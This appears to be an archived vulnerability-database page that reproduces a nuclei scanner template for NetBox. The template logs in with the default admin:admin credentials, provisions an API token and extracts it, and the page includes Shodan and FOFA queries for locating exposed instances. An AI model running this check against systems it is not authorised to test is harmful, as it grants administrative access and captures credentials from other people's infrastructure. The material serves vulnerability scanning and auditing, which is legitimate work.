---
title: 'netbox-default-login: NetBox - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: netbox-community
product: NetBox
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/netbox/netbox-default-login.yaml
biupoc_url: https://poc.biu.life/ti/1pMVhvWTSC0zj6FZAr95BNod_dqXLYE5RWHpcNM7-HbBp614RLAN7wEBK9vEo1pHibBUhzQsT1hsHKfVRo5bN5Henswbh3iSPh6GiQ
references:
- https://pentest-tools.com/vulnerabilities-exploits/netbox-default-admin-credentials_29099
- https://github.com/netbox-community/netbox-docker
- https://github.com/netbox-community/netbox/issues/364
- https://github.com/netbox-community/netbox-docker/discussions/673
- https://www.reddit.com/r/Netbox/comments/18gng82/default_login_not_admin_admin_but_guide_said_it/
- https://s4e.io/tools/netbox-default-admin-credentials-scanner
- https://netboxlabs.com/docs/netbox/installation/netbox/
- https://modemly.com/login-to-NetBox-Blue
- https://cve.imfht.com/poc_detail/d52b8ea183554b0a089526e6dc11961651951d17
---

# netbox-default-login: NetBox - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1pMVhvWTSC0zj6FZAr95BNod_dqXLYE5RWHpcNM7-HbBp614RLAN7wEBK9vEo1pHibBUhzQsT1hsHKfVRo5bN5Henswbh3iSPh6GiQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NetBox
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected that NetBox was using the default credentials admin:admin. The official netbox-docker deployment set SUPERUSER_NAME=admin and SUPERUSER_PASSWORD=admin by default.

## PoC

```yaml
id: netbox-default-login

info:
  name: NetBox - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected that NetBox was using the default credentials admin:admin. The official netbox-docker deployment set SUPERUSER_NAME=admin and SUPERUSER_PASSWORD=admin by default.
  reference:
    - https://github.com/netbox-community/netbox-docker
    - https://docs.netbox.dev/en/stable/integrations/rest-api/#authenticating-to-the-api
  metadata:
    verified: true
    max-request: 2
    vendor: netbox-community
    product: netbox
    shodan-query: 'http.title:"NetBox"'
    fofa-query: 'title="NetBox" || body="netbox-community"'
  tags: default-login,netbox,auth

variables:
  username: "admin"
  password: "admin"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /login/ HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains_all(to_lower(body), "netbox", "csrfmiddlewaretoken")'
        condition: and

  - raw:
      - |
        POST /api/users/tokens/provision/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Accept: application/json

        {"username":"{{username}}","password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 201'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"key\"", "\"user\"", "\"username\"")'
        condition: and

    extractors:
      - type: regex
        name: api_token
        part: body
        regex:
          - '"key"\s*:\s*"([a-f0-9]{40})"'
# digest: 4a0a0047304502205f727d9d56418421260097f5213ffb63af5b14514b46e7a673347055158e1443022100e49ae23b3cc7ff68916638f18e5a91bfd248e0cb96642c333cbee027c44cdda5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_netbox-default-login-netbox-default-admin-credentials.yaml`](../../pocs/2026/2026_netbox-default-login-netbox-default-admin-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/netbox/netbox-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/netbox-default-admin-credentials_29099
- https://github.com/netbox-community/netbox-docker
- https://github.com/netbox-community/netbox/issues/364
- https://github.com/netbox-community/netbox-docker/discussions/673
- https://www.reddit.com/r/Netbox/comments/18gng82/default_login_not_admin_admin_but_guide_said_it/
- https://s4e.io/tools/netbox-default-admin-credentials-scanner
- https://netboxlabs.com/docs/netbox/installation/netbox/
- https://modemly.com/login-to-NetBox-Blue
- https://cve.imfht.com/poc_detail/d52b8ea183554b0a089526e6dc11961651951d17
